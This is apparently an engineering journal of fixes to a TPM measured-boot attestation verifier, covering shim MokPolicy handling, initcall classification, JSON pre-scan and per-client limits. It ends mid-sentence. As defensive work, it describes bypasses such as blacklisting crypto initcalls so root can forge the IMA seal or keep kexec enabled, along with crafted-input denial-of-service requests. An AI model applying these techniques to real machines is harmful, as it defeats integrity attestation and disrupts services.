# Round 4b: results, prover, diff reviews and skeptic verdicts

Generated from the workflow journal. Paths are relative to the repository root.

## Engineer bootpath

**Closed:**

- M1 (MokPolicy in PCR 14 after MokListTrusted): I reviewed and kept the interrupted engineer's approach, and corrected its claims: MokPolicy exists since shim 15.6, not 15.7 (mok.c of 15.4 to 16.1 compared). measured._pcr14_positions() accepts one MokPolicy event only if all of these hold: it directly follows MokListTrusted; its digest is SHA-256(0x00) or SHA-256(0x01) (MOK_POLICY_REQUIRE_NX is the only bit shim defines); and the shim build that ran logs it there. That last fact is shim-allowlist.json 'pcr14_log', read from the binary's MOK state table by tools/refvalues.py. The value is reported only (MeasuredBoot.mok_policy) and never makes a check pass. MokSBState is now placed by its digest-bound PCR 7 event, because MokSBState, MokListTrusted and MokPolicy can all log SHA-256(0x01): without that, [MokSBState, MokListTrusted] could be relabelled as [MokListTrusted, MokPolicy]. Sources checked: shim 16.1 mok.c (table, mirror_one_mok_variable, import_one_mok_state), tpm.c and pe.c. All 20 allowlist entries match the source of the shim version their SBAT names. Genuine boots (VIRTUAL TPM, Fedora 45 shim 16.1-7): MokPolicy 0x01, MokPolicy 0x00, untrust-mok plus MokPolicy, and MokSBState plus MokPolicy. The reviewer's ff_matrix.py (unchanged copy) changes only in row M1: not_met before, met_on_virtual_tpm now. The six genuine vectors are in genuine_vectors.txt: the five old ones are unchanged, and the new fc45-mokpolicy fails only what stock Fedora fails. (test: tests/test_bootpath_r4b.py::test_m1_*. The regression tests fail on the snapshot and pass now; the nine 'anything else in PCR 14' guard cases pass on both. The new vector also runs through 13 existing parametrised tests.; evidence: evidence/fixes/round4b/bootpath/vm_genuine_boots.log (part M), ff_matrix-pre-r4b.txt, ff_matrix-now.txt, pcr14_log_crosscheck.txt, genuine_vectors.txt, counterfactual-pre-r4b.txt, mutations.txt)
- DV-R02 support (initcall classification in ima_seal_params): The classification is complete for the IOMMU, LSM/integrity, kexec, TPM and key/certificate objects of the TGOS kernel, and for its BPF initcalls that are named bpf/btf or built from trampoline.o/helpers.o. I checked it against System.map (991 initcalls, identical in tgos:dev2 and tgos-nvidia:dev); every listed name matches Linux v7.3.5 at the same source line. Each of the 6 measured sysctls has its registering initcall (yama has none: it registers from security_init). Names the old fragments missed: printk_late_init (registers kptr_restrict and dmesg_restrict), ir_dev_scope_init, btf_vmlinux_init, init_trampolines, kfunc_init, asymmetric_key_init, x509_key_init. NEW GAP found and closed: IMA's first PCR 10 extension also needs crypto_sha256_mod_init, crypto_sha1_mod_init, ecdh_init (the HMAC session of every TPM2_PCR_Extend), cryptomgr_init and acpi_init. Live on Fedora 7.2.11, PCR 10 read all zeros with the sha256, sha1 or ecdh initcall blacklisted while the TPM worked. With cryptomgr_init the kernel logged 'ima: Can not allocate sha256 (reason: -110)', with acpi_init 'No TPM chip found'. So root could fabricate the whole seal. On the old tree such a line without tgos.mode=protected was met_on_virtual_tpm with MB-2 saying 'seal verified'. These five are now in `disables`, so MB-2 and K-6 fail on every line. 53 other crypto/key initcalls blacklisted together left the seal intact. Because K-6 now counts unknown names on every line, I added the three initcalls that Red Hat's RHSB-2026-002 recommends against CVE-2026-31431 (algif_aead_init, af_alg_init, crypto_authenc_esn_module_init) to HARMLESS_INITCALLS. (test: tests/test_bootpath_r4b.py::test_dvr02_* with tests/fixtures/kernel/initcalls-7.3.5-ogc3.1.fc45.x86_64.tsv. All fail on the snapshot except the TPM area case, and all pass now. The reviewer's r02 script (unchanged copy): cases B, C2 and the local case were met before; B, C1, C2 and local are not_met now; control A stays met.; evidence: evidence/fixes/round4b/bootpath/initcall_classification.txt, dvr02_repro.txt (before and now), r02-pre-r4b.txt, r02-now.txt, vm_genuine_boots.log (part I), vm_ima_closure.log, vm_ima_closure-run1.log, vm_cryptomgr.log, counterfactual-pre-r4b.txt, mutations.txt, fetch_sources.log, fetch_sources_2.log)
- Unbounded cost of a crafted command line in ima_seal_params (found while working on DV-R02; pre-existing): An attester-supplied line of any length is only marked malformed, not cut. The old code was quadratic in the names of one initcall_blacklist=: 100,000 distinct names took 30 s of CPU and 400,000 took 270 s (the 270 s figure is from an unsaved scratch run). Its text also grew with the line. Now at most four times the kernel's command-line size is judged; a longer line gets a fail-closed 'not judged' finding, and a finding spells out at most 6 names. Every word the kernel keeps (2047 bytes) is still judged. (test: tests/test_bootpath_r4b.py::test_dvr02_a_crafted_line_costs_bounded_time_and_text and ::test_dvr02_every_word_the_kernel_keeps_is_judged; evidence: evidence/fixes/round4b/bootpath/long_line_cost.txt)
- IMA mem (optional): eventlog/ima.py ImaEntry now uses dataclass slots, shares one template name object per parsed list (not sys.intern, because the names are untrusted), and derives `fields` from hash_input instead of storing copies. Validation still happens in parse(). Live bytes per genuine entry: 693 to 333 (-52%). Peak RSS increase for 150,000 genuine entries: 107 to 50 MiB. Verifier worst case (300,000 minimal entries, round 4's own script): 120 to 89 MiB. Entry count, PCR 10 replay and first entry are identical. (test: tests/test_bootpath_r4b.py::test_parsed_ima_entries_are_compact_and_say_the_same (683 bytes per entry on the snapshot, limit 450) and the guard ::test_legacy_ima_entries_keep_their_fields; evidence: evidence/fixes/round4b/bootpath/ima_mem.txt)
- DS-2 (self-cleaning bytecode-guard test): The guard judges the suite's loader in a private tmp_path copy of the script's directory. A __pycache__ that another process leaves in image/files can no longer fail the test, and the test never deletes it. A control import shows that bytecode does appear without the suppression. The result does not depend on PYTHONDONTWRITEBYTECODE or PYTHONPYCACHEPREFIX. With a stray .pyc the old guard fails and the new one passes; a loader that no longer suppresses bytecode still fails the new guard. (test: tests/test_image_runtime.py::test_loading_the_script_leaves_no_bytecode_in_image_files; evidence: evidence/fixes/round4b/bootpath/ds2_guard.txt)

**Not closed / notes:**

- OPEN REGRESSION IN ANOTHER ENGINEER'S FILE (verdict, src/tgos/policy/cmdline.py, seen at sha256 1bc2448f9870): as_written() rebuilds cmd.spelled() for every token, so a measured line with many repeated IOMMU words is quadratic. 4,000 x 'intel_iommu=off' costs 1.2 s; 50,000 (a 1.7 MB log) was still running after 120 s, against 0.2 s on the pre-round-4b tree. This is a CPU freeze of the same kind as DS-1. Evidence: evidence/fixes/round4b/bootpath/long_line_cost.txt; re-run long_line_cost.py after the fix.
- M1 remainder, by design: MokPolicy directly after MokListX stays rejected (the machine has MokListTrusted set through `mokutil --untrust-mok`, so shim omits that measurement). MokPolicy 0x01 and MokListTrusted log the same digest, and the brief asks for exactly the position after MokListTrusted. It now has its own reason and remediation. Other MokPolicy values also stay rejected.
- On a line without tgos.mode=protected, MB-2 does not fail for an initcall TGOS does not know (e.g. foo_driver_init) and still says 'seal verified', although nobody can say whether IMA depends on that initcall. The verdict is still not_met, because K-6 counts the name on every line. MB-2 fails only for the proven IMA dependencies.
- The list of initcalls IMA needs was searched empirically only among the built-in crypto and key initcalls. Other initcalls were judged from the source (acpi_init also live).
- The live initcall boots used Fedora 45's 7.2.11 kernel, not the TGOS kernel, because lab rules allow no TGOS VM. For the TGOS kernel the names and source lines are proven from System.map and v7.3.5, not by a boot. Live coverage: the four sysctl initcalls, pci_iommu_init and the five IMA dependencies. The other listed names are proven from source only.
- PCR 10 was not read for two variants. With cryptomgr_init blacklisted the guest ended in emergency mode (its modules cannot be verified either), so the proof is the kernel message 'ima: Can not allocate sha256 (reason: -110)'. With acpi_init blacklisted there is no /dev/tpm0.
- fips=1 was checked in the source only (crypto/testmgr.c allows sha1, sha256 and ecdh-nist-p256), not booted.

**Proposed doc changes:**

- docs/threat-model.md, section R13: replace the bullet '- optional extra shim measurements can trip MB-2;' (this supersedes round 4's proposal for the same bullet) with: "- optional extra shim measurements: since round 4b (M1) shim's `MokPolicy` measurement in PCR 14 is accepted once, directly after `MokListTrusted`, only for a listed shim build whose own MOK table logs it there (`data/reference/shim-allowlist.json` `pcr14_log`, read from the binary) and only with the digest of 0x00 or 0x01 (genuine vector `tests/vectors/fc45-mokpolicy`). MB-2 and K-1 still fail for any other MokPolicy value, and for MokPolicy on a machine after `mokutil --untrust-mok` (shim then omits MokListTrusted, and MokPolicy 0x01 logs the same digest). A boot on which shim runs MokManager (a pending MOK request left with 'Continue boot' or its countdown) passes when that MokManager is the one listed with the shim build (`mokmanager`; genuine vector `tests/vectors/fc45-mokmanager`); any other image logged as MokManager fails MB-2 and K-1 for that boot only (reboot once);"
- docs/threat-model.md, table row 'T: post-boot PCR 14 (`MokList*`) append': append to the mitigation cell: " Round 4b: `MokPolicy` (0x00 or 0x01) is accepted once directly after MokListTrusted for shim builds that log it there. Root can append that event too, which changes nothing, because no check uses its value. MokSBState is placed by its digest-bound PCR 7 event (shim measures it there first), so `[MokSBState, MokListTrusted]`, which has the same digests, cannot be relabelled as `[MokListTrusted, MokPolicy]` (tests/test_bootpath_r4b.py)."
- docs/threat-model.md, table row 'T: keep IMA from sealing through measured kernel parameters (round 3)'. Attack cell, append: "; round 4b: `initcall_blacklist=` of an initcall that IMA's first TPM extension needs: `crypto_sha256_mod_init`, `crypto_sha1_mod_init`, `ecdh_init` (the HMAC session of every TPM2_PCR_Extend), `cryptomgr_init`, `acpi_init`. Live: with the sha256, sha1 or ecdh initcall blacklisted PCR 10 stays zero while the TPM works, so root can fabricate the whole IMA list". Mitigation cell, replace 'any `initcall_blacklist`' with "any `initcall_blacklist` name outside `measured.HARMLESS_INITCALLS` (CPU-frequency and firmware-framebuffer initcalls, and the three AF_ALG initcalls that Red Hat's RHSB-2026-002 recommends against CVE-2026-31431)" and append: " The initcalls IMA needs (`measured.IMA_DEPENDENCY_INITCALLS`) fail MB-2 on every line, and K-6 counts every name outside the harmless list on every line, protected or not." Status cell, append: "; tests/test_bootpath_r4b.py; evidence/fixes/round4b/bootpath/dvr02_repro.txt, vm_genuine_boots.log, vm_ima_closure.log, vm_cryptomgr.log"
- docs/threat-model.md, new row after the one above: "| T: switch a measured guarantee off by skipping the initcall behind it (round-4 review DV-R02) | `initcall_blacklist=kexec_core_sysctl_init` (the sysctl is never registered, so the measured `sysctl.kernel.kexec_load_disabled=1` is 'parameter not found' and kexec stays enabled), `printk_late_init` (kptr_restrict, dmesg_restrict), `bpf_syscall_sysctl_init`, `init_events_core_sysctls`, `pci_iommu_init` (no IOMMU groups) | `measured.SECURITY_INITCALLS` and `SYSCTL_REGISTRARS` name them for the TGOS kernel (System.map, Linux v7.3.5). K-6 counts them, and every initcall not known to be harmless, on every line; K-4 fails when the kexec initcall is blacklisted and IO-1 when an IOMMU one is. Not reachable this way: lockdown, the BPF LSM, Landlock, IPE and `kernel.yama.ptrace_scope` (set up by security_init(), not by initcalls) | **[MITIGATED]** tests/test_bootpath_r4b.py; live: evidence/fixes/round4b/bootpath/vm_genuine_boots.log part I |"
- docs/attestation-protocol.md, section 9 (MOK binding via PCR 14), append: "shim logs PCR 14 in the order of its own table: `MokList`, `MokListX`, then, each only when it has data on that boot, `MokSBState` (image validation disabled: an anomaly), `MokListTrusted` and `MokPolicy`. The names are not hashed, so the verifier binds the digests by position. `MokPolicy` is accepted once, directly after `MokListTrusted`, only for a shim build whose table logs it there (`pcr14_log` in `data/reference/shim-allowlist.json`) and only with the digest of 0x00 or 0x01; its value is informational. Any further PCR 14 event fails MB-2 and K-1."
- docs/requirements-matrix.md, MOKBIND line: change '(`MokList`, `MokListX`, `MokListTrusted`, `MokSBState`, each NUL-terminated)' to '(`MokList`, `MokListX`, `MokSBState`, `MokListTrusted`, `MokPolicy`, each NUL-terminated; the last three only when they have data on that boot)'.
- docs/requirements-matrix.md, EAC-7 row, after 'after kexec registers it in a `late_initcall` *(fact-check)*': insert "; a measured `initcall_blacklist=kexec_core_sysctl_init` therefore leaves the sysctl unregistered and kexec enabled, so K-4 and K-6 fail on such a line (DV-R02)".
- DEVELOPMENT.md, new evidence entry: "E-0xx (round 4b, 2026-12-07): genuine MokPolicy boots. Throwaway VM fix4b-bp-mokpolicy (Fedora-Cloud-Base-Generic-45-1.4 overlay, OVMF Secure Boot, swtpm = VIRTUAL), deleted afterwards. shim's boot-services-only variables were written into the VM's own variable store with virt-fw-vars. shim-x64 16.1-7 logged MokPolicy as PCR 14 #36 directly after MokListTrusted (#35) with SHA-256 of the value (0x01 and 0x00). With MokSBState=1 it logged MokSBState in PCR 7 (#34) and PCR 14 (#35), then MokListTrusted and MokPolicy. After untrust-mok MokPolicy takes MokListTrusted's place. Vector: tests/vectors/fc45-mokpolicy; logs: tests/fixtures/eventlogs, evidence/fixes/round4b/bootpath/vm_genuine_boots.log."
- DEVELOPMENT.md, new evidence entry: "E-0xx (round 4b, 2026-12-07): initcalls IMA's seal depends on. On Fedora 7.2.11, with crypto_sha256_mod_init, crypto_sha1_mod_init or ecdh_init blacklisted, PCR 10 is all zeros after boot while the TPM works. With cryptomgr_init IMA fails after 247 s ('Can not allocate sha256 (reason: -110)'). With acpi_init IMA runs in TPM-bypass. 53 other crypto/key initcalls blacklisted together leave the seal intact. Before the fix, a TGOS protected line without tgos.mode=protected plus any of the five was met_on_virtual_tpm and MB-2 said 'seal verified' (evidence/fixes/round4b/bootpath/dvr02_repro.txt)."
- DEVELOPMENT.md (decision log), if the lead agrees: "Round 4b bootpath: the three AF_ALG initcalls that RHSB-2026-002 recommends against CVE-2026-31431 are harmless on every line. TGOS's kernel has AF_ALG built in, so the boot parameter is the only way to apply that mitigation, and it removes nothing TGOS relies on."
- Wherever the verifier's memory bound is documented (E-042 / round 4 protocol): "Round 4b: a parsed IMA entry costs 333 bytes instead of 693 (genuine entries); the worst appraisal (300,000 minimal entries) peaks at +89 MiB instead of +120 MiB (evidence/fixes/round4b/bootpath/ima_mem.txt)."

**Interfaces:** 1. verdict, PLEASE FIX: cmdline.as_written() is quadratic (see not_closed). Build the {normalised token: spelled token} map once per KernelCmdline (cached on the object) instead of calling cmd.spelled() per token. Add a crafted-line test, e.g. 50,000 x intel_iommu=off.

2. measured.ImaSealParams
- `disables`: MB-2 and K-6 on every line. It now also holds measured.IMA_DEPENDENCY_INITCALLS (crypto_sha256_mod_init, crypto_sha1_mod_init, ecdh_init, cryptomgr_init, acpi_init).
- `security_initcalls` (new): the subset of `protected_only` that blacklists an initcall known to be security-relevant.
- `protected_only` also holds the unknown names. K-6 must keep counting every initcall_blacklist= finding on every line, as checks._k6_seal_findings does now.
- A mixed list reports the IMA/TPM findings and the security ones separately, so several findings can start with the same parameter.
- A line far over 2047 bytes adds a `weakens` finding 'not judged'.

3. New names in measured.py: IMA_DEPENDENCY_INITCALLS, SECURITY_INITCALLS, SYSCTL_REGISTRARS, security_initcall_reason(name) -> str | None, and blocked_sysctls(cmd) -> {sysctl: [initcalls]}, which checks._kexec_sysctl_blocked already uses. HARMLESS_INITCALLS gained algif_aead_init, af_alg_init and crypto_authenc_esn_module_init. A new sysctl in data/protected-kargs.conf needs an entry in SYSCTL_REGISTRARS; a test enforces this.

4. MeasuredBoot.mok_policy: int | None (new, informational). Optional for the verdict engineer: add it to MB-2's evidence. New phrase constant measured.P_MOKPOLICY; boot_problem_remediation() handles it.

5. measured.interpret(log, bound_pcrs, shims): `shims` now also decides whether the build that ran logs MokPolicy. collectors.py and verifier/service.py still do not pass it, so the installed shim-allowlist.json is used. Recommended: shims=wk.shims in both. Without it, a verifier with its own --wellknown directory and a newer shim entry rejects MokPolicy for that shim.

6. Shim allowlist
- Entries carry 'pcr14_log' (a list of distinct MOK variable names; the loader raises on a malformed or conflicting value). wellknown.ShimBuild has pcr14_log and logs_after(earlier, later).
- tools/refvalues.py: new `add-pcr14 --root DIR...`. `add-package` records the field, or prints a NOTE if the table cannot be read. `verify --root` re-reads the binaries.

7. eventlog.ima.ImaEntry has slots, `fields` is a derived property, and the constructor is (index, pcr, template_digest, template, hash_input, legacy=None). service.py's comment '~300 bytes of objects per entry' is now accurate (257 to 333 measured).

8. protocol (tests/test_protocol_hardening.py): please add "fc45-mokmanager": "not_met" and "fc45-mokpolicy": "not_met" to EXPECTED_VERDICT.

9. Evidence scripts that load image/files helpers should run with python3 -B.

**False-fail risks:** New or remaining failures of honest configurations:
- Any initcall_blacklist= name outside the 10 known-harmless ones now fails K-6 on EVERY line, not only protected ones (lead decision DV-R02, implemented in checks.py). An honest hardware workaround that names another driver's initcall on a non-TGOS or General line therefore starts failing. The remediation names the parameter to delete. The security mitigation I found that distributions publish for this parameter (CVE-2026-31431: algif_aead_init, af_alg_init, crypto_authenc_esn_module_init) is accepted on every line, including the protected one, where it failed before.
- MB-2 now also fails on every line that blacklists crypto_sha256_mod_init, crypto_sha1_mod_init, ecdh_init, cryptomgr_init or acpi_init. I know of no honest use.
- M1: MokPolicy still fails MB-2 and K-1 in four cases, all of which failed before:
  - the value is not 0x00 or 0x01, including a future shim that defines more bits, until measured.MOK_POLICY_REQUIRE_NX is extended;
  - MokListTrusted exists (`mokutil --untrust-mok`);
  - the shim build has no pcr14_log;
  - a verifier uses its own --wellknown list with a newer shim than the installed list and does not pass shims=wk.shims.
- A measured line longer than 8192 bytes gets a 'not judged' finding. The kernel keeps 2047 bytes and such a line already failed MB-2 as malformed, so no honest line is affected.

No honest control changed for the worse:
- the five existing genuine vectors keep their verdicts and failing sets (tgos-dev-protected met_on_virtual_tpm, the others not_met);
- in the reviewer's false-fail matrix only row M1 changed, from not_met to met;
- the matrix's Bazzite hardware and NVIDIA kargs rows and the CPU-frequency/framebuffer initcalls stay accepted.

**Tests:** Full suite on the shared repo, including the other engineers' state at that moment (2026-12-08T00:35Z): 1221 passed, 1 skipped (evidence/fixes/round4b/bootpath/unit-suite-shared-repo.txt). After that run I changed only one test docstring and re-ran that file.

Private tree (pre-round-4b snapshot plus only my files): 985 passed, 1 skipped = baseline 924 + 13 existing tests that now also run on the new vector + 48 new ones (unit-suite-private-tree.txt).

Counterfactual, tests/test_bootpath_r4b.py on the pre-round-4b code and data: 37 failed, 11 passed (10 guards and the TPM area case). Current files: 48 passed (counterfactual-pre-r4b.txt). Some of the 37 fail only because the new interface does not exist there; the output shows the reason for each.

Mutation check: 31 targeted mutations, 0 survived (mutations.txt).

Lab: my throwaway VMs fix4b-bp-mokpolicy, fix4b-bp-imaclosure and fix4b-bp-cryptomgr are deleted. One run was cut off by the 8 GB WSL restart and repeated with a 2 GB guest. /srv/tgos-lab/r4b-bootpath keeps only the fetched sources, System.map/config and the raw captures.

## Engineer protocol

**Closed:**

- DS-1 (linear-time JSON pre-scan): src/tgos/verifier/service.py: the string token of _JSON_TOKEN now ends at the next unescaped quote OR at the end of the body: rb'"[^"\\]*(?:\\.[^"\\]*)*(?:"|\\?\Z)|[\[\]{}]' with re.DOTALL (the skeptic's candidate). No match attempt can fail any more, so every byte is scanned once.

Independent verification:
- Exhaustive over all 12,093,235 strings of up to 9 characters from {quote, backslash, [, ], newline, a}. The token matches at every quote; the round-4 regex fails at 9.9 million of them. json_body_problem() equals a byte state machine, and no valid JSON deeper than max_depth gets through.
- 21,011 generated bodies x 3 limit sets give the same answer.

My mutation run showed that re.DOTALL is load-bearing: an escaped newline would bring the freeze back. The first version of the test missed that; it is covered now. json.loads and the appraisal of 17 oversized event logs are also linear, so I found no second request of this kind.

Reviewer's repro re-run live (my own verifier, pre-r4b against fixed):
- one 1 MiB session body: 10.2 s with /healthz stalled 9.9 s, now 0.00 s and no stall;
- four at once: /healthz stalled 30 s, now 0.01 s;
- a 256 KiB evidence body: 110 s, now 0.01 s;
- verifier CPU: 161.5 s, now 0.1 s.

s5_honest_limits: the genuine evidence, up to 2,048 IOMMU groups and the 16-certificate chain still pass. (test: tests/test_round4b_protocol.py: test_ds1_crafted_bodies_at_the_endpoint_limits_are_refused_in_linear_time (killable child process; 1 s bound per 1 MiB session body, 5 s per 32 MiB evidence body; three body kinds), test_ds1_prescan_agrees_with_an_independent_byte_state_machine, test_ds1_one_crafted_session_request_no_longer_freezes_the_verifier (real HTTP). All three fail on the pre-r4b tree.; evidence: evidence/fixes/round4b/protocol/s1_live.txt, s5_honest_limits.txt, s1_body_check_cpu.txt, ds1_exhaustive.txt, ds1_verify_candidate.txt, ds1_json_loads_shapes.txt, appraisal_amplification.txt, counterfactual-pre-r4b.txt, mutations.txt)
- P-SESS (per-source-address caps, honest NAT margin): src/tgos/verifier/service.py and cli.py. One client address gets:
- at most 64 open sessions. Beyond that HTTP 429 with Retry-After, before the body is read;
- 8 connections served at a time. Further ones wait up to 10 s for one of the address's own slots, then get 429;
- 32 of the 72 server threads.

503 stays the answer for the global limits. The options --max-sessions-per-client and --max-connections-per-client default to 1/16 and 1/2 of the global limits. Setting them to the global limits switches the per-address limits off (reverse proxy). All of 127.0.0.0/8 counts as one address, because a local process can use any of it.

Corrected in the interrupted run's code:
- it refused the 9th simultaneous connection of an address at once. Of 16 honest simultaneous evidence uploads behind one NAT it served 8, where round 4 served all 16. Connections now wait instead;
- it counted every loopback address as a separate client;
- it wrote the client address next to the EK pseudonym into the audit log (removed);
- a lowered --max-connections would have switched the per-address limit off silently.

Results:
- The prover's lockout: the attacker stops at 64 sessions (before: 1,024) and the honest TPM gets its session.
- One address sending the most expensive evidence on 16 connections: an attester elsewhere gets 5 of 5 attestations through, at most 5.3 s each (before: 2 of 12).
- Honest NAT: 32 simultaneous uploads from one address are all served (before: 23 of 32).
- The real agent with a vTPM behind QEMU's NAT (VIRTUAL) attests in 0.7 s, and in 1.9-2.8 s while other clients keep the address's slots busy. When the address's sessions are all taken it prints the 429 reason, and it works again once they expire. (test: tests/test_round4b_protocol.py, 13 tests: client_key, ClientSlots, session limit in-process and over HTTP, loopback, connection slots, thread flood, burst waits for its turn, 64 attestations behind one address, the real agent at the limit, reverse-proxy setting, serve() bounds, CLI defaults. All fail on the pre-r4b tree.; evidence: evidence/fixes/round4b/protocol/session_cap_lockout.txt (prover's repro), psess_live.txt, psess_nat_burst.txt, psess_appraisal_load.txt, psess_session_open_time.txt, nat_attest_live.txt (VIRTUAL), counterfactual-pre-r4b.txt, mutations.txt)
- PROTO-1 memory bound (NEW finding made while re-checking P-SESS; the hole was already in round 4): Round 4's computed bound (822 MiB) did not hold under sustained load. glibc keeps freed blocks of just under 32 MiB, which is exactly MAX_BODY, in per-thread arenas, so the bodies of finished requests add up.

serve() now calls give_freed_bodies_back(), which fixes malloc's mmap threshold with mallopt, so freed bodies return to the kernel.

Measured with 64 bodies at a time from 4 addresses, six rounds: round 4 reaches 1,460 MiB and stays at 1,107 MiB when idle; now 622 MiB at most and 41 MiB when idle. The most expensive valid evidence from 2 addresses on all 16 slots peaks at 817 MiB (MemoryMax is 2 GiB). (test: tests/test_round4b_protocol.py::test_the_memory_of_freed_request_bodies_goes_back_to_the_kernel (the real `tgos verifier` process; on the pre-r4b code it fails with 163 MiB when idle); evidence: evidence/fixes/round4b/protocol/psess_memory.txt, psess_appraisal_load_two_addresses.txt)
- DV-R07 (boot snapshot waits for the splash): packaging/dashboard/tgos-status.service: After=local-fs.target tpm2.target plymouth-quit.service plymouth-quit-wait.service, ordering only.

plymouth-quit.service is my addition to the brief. With plymouth-quit-wait.service masked (a common 'faster boot' tip) that ordering alone is void, and the false fail came back in my first live run.

Live in a Fedora 45 VM with the image's protected-mode units, the same plymouth build and systemd 262 (VIRTUAL):
- plymouth, old unit: snapshot not_met (PM-2: plymouthd) in 3 of 3 boots. New unit: met_on_virtual_tpm in 3 of 3, started about 0.03 s after plymouthd quit; multi-user.target is reached about 0.2 s later.
- no plymouth, 4 boots each: the snapshot starts 0.026 s (old) and 0.030 s (new) after basic.target, so there is no wait and no delay.
- plymouth.enable=0, or plymouth-quit-wait masked: no hang, met_on_virtual_tpm.

Deadlock check against localhost/tgos:dev2 (read-only): systemd-analyze verify finds no ordering cycle in the boot transaction. That also holds with the runtime dependency added as an edge (`plymouth --wait` ends only after plymouth-quit or the display manager). A control unit that would hang at runtime is reported only with that edge, so the check works. Only multi-user.target is ordered after the snapshot. In the image only the Framework fan-control unit and the boot-check unit wait for that target, nothing in the login path.

Source check: in plymouth 26.134.222, `plymouth --wait` exits 0 at once when no daemon runs. (test: tests/test_dashboard_packaging.py::test_the_boot_snapshot_waits_for_the_splash_without_depending_on_plymouth (fails on the pre-r4b tree; 4 mutations killed); evidence: evidence/fixes/round4b/protocol/dvr07_live.txt (SUMMARY at the end; VIRTUAL), dvr07_image_checks.txt, dvr07_reviewer_repro.txt)

**Not closed / notes:**

- DV-R07 is not proven on a booted TGOS image. I may not build or boot one, so it is proven in a Fedora 45 VM with the image's units and statically against localhost/tgos:dev2. Check it on 0.1.2 (command under interfaces).
- P-SESS limits by design, shown openly in evidence/fixes/round4b/protocol/psess_live.txt and psess_appraisal_load_two_addresses.txt. 16 client addresses together fill the session table. 2 addresses take all 16 connection slots (an attester elsewhere then got 1 of 15 attestations through). Clients behind one address share its limits, so one lab guest can lock the other guests out for up to 120 s with 64 abandoned sessions. A public verifier needs a proxy with its own limits.
- NEW residual, not fixed and not in my work list: stored evidence has no size limit. Every appraised evidence body (up to 32 MiB) is kept in <state>/results/, also for a software TPM whose EK certificate chains to no anchor. One client address stored 1.6 GiB in 30 s (psess_appraisal_load.txt, 'state dir'). Proposal: a byte budget for stored evidence (for example 2 GiB), beyond which only the SHA-256 and an audit note are kept. Your decision, because it changes what is archived.
- CPU is not rate-limited per address. One unauthenticated 29 KiB session request with 16 same-name RSA-3072 chain certificates costs 0.29 s of CPU (an honest one about 0.6 ms). It does not stall other threads (1.4 ms at most), so it is load, not a freeze like DS-1: session_request_cpu.txt.
- The agent does not retry after 429 or 503. It prints the reason and exits 2, as before for 503.
- If the splash never ends (plymouth-quit.service masked and no display manager ends it), there is no boot snapshot until it does, and an on-demand start should queue behind it too (not measured). multi-user.target is not reached in that state either, with or without this change (case H1 in dvr07_live.txt: the snapshot followed 0.04 s after `plymouth quit` ended the splash).
- tgos-verifier.service (port 8080) was not running when I checked at the start of this run. I did not touch it; it needs a start from the final code with lab/verifier-start.sh.

**Proposed doc changes:**

- docs/attestation-protocol.md, section 2, table row `GET /v1/verifier`: replace the purpose with: verifier identity: name, version, disclaimer, Ed25519 public key, `require_physical_tpm`, `qualified_signer_check`, and the limits in force (section 2.1): `max_connections`, `max_connections_per_client`, `max_appraisals`, `max_open_sessions`, `max_sessions_per_client`, `max_body` (`session_request`, `evidence`)
- docs/attestation-protocol.md, section 2: replace the two paragraphs below the endpoint table (from 'Body limit 32 MiB' to 'and `max_connections`.') with the section below. It also replaces the paragraph I proposed for this place in round 4.

### 2.1 Limits

The path is routed before any byte of the body is read. Before `json.loads` runs, a scan that takes linear time for every body bounds the JSON structure (reviews PROTO-1 and DS-1).

| What | Limit (option) | Beyond it |
|---|---|---|
| Request body | session request 1 MiB; evidence 32 MiB (it carries the IMA list) | `413`, drained up to 4x the limit so that the client reads the reason |
| JSON structure | session request: depth 8, 64 arrays/objects, 4,096 separators, 4,096 strings, 1,024 escapes; evidence: depth 32, 20,000, 250,000, 250,000, 65,536; ASCII only | `400`, never parsed |
| Open sessions | 1,024 in total (`--max-open-sessions`) | `503` |
| | 64 per client address (`--max-sessions-per-client`, default 1/16 of the total) | `429` |
| Connections served at once | 16 in total (`--max-connections`) | `503` at once |
| | 8 per client address (`--max-connections-per-client`, default half of the total) | the connection waits up to 10 s until one of its address's own ends, then `429`; from the 33rd connection of one address on, `429` at once |
| Evidence parsed and appraised at once | 2 (`--max-appraisals`) | waits up to 60 s, then `503`; the session stays open |
| IMA list | 300,000 entries (a genuine SHA-2 list that fits 32 MiB has at most ~286,000) | no IMA seal, MB-2 fails |
| Time to deliver a request | 30 s per socket operation, 120 s in total | connection closed |
| Session | 120 s, single use | `400` |

`503` means that the verifier is at its limit, `429` that this client address is at its own (review P-SESS). Both carry `Retry-After: 5`. Neither is a verdict: nothing is signed, and a session that was open stays open until it expires. The agent prints the reason (exit code 2) and does not retry by itself.

**Client address:** the IPv4 address (the verifier listens on IPv4 only). All of 127.0.0.0/8 counts as one, because a local process can use any of it. Machines behind one NAT share that address's limits, and so do all lab guests (QEMU's NAT makes them 127.0.0.1). The margin for honest NATs: a session is open only while its attestation runs (at most 1 s in all 87 genuine lab attestations, virtual TPMs), so 64 means 64 attestations in progress at the same moment; the lab never had more than 6 open. Requests sent at the same instant wait for their turn: 32 simultaneous evidence uploads from one address were all served, where the round-4 code refused 9 of them ([measurement](../evidence/fixes/round4b/protocol/psess_nat_burst.txt)).

**Behind a reverse proxy** every client has the proxy's address. Start the verifier with `--max-sessions-per-client 1024 --max-connections-per-client 16` (the global limits, which switches the per-address limits off) and limit clients in the proxy.

**What per-address limits cannot stop:** 16 addresses together fill the session table, 2 addresses take all connection slots, and a client that shares its address with an attacker shares its limits. A verifier on a public network needs a proxy with its own limits.
- docs/attestation-protocol.md, section 11 'Failure semantics': replace the row '| more than `max_connections` concurrent connections | `503`, `Retry-After: 5` |' with these two rows (they also replace the two 503 rows I proposed in round 4):
| the verifier is at a limit: `max_connections` connections, `max_open_sessions` open sessions, or no free appraisal slot within 60 s | `503`, `Retry-After: 5` (section 2.1) |
| this client address is at its own limit: `max_sessions_per_client` open sessions, or none of its `max_connections_per_client` connections ends within 10 s | `429`, `Retry-After: 5` (section 2.1) |
- docs/threat-model.md, section 4.5: replace the row 'D: burn a session / exhaust verifier workers' with:
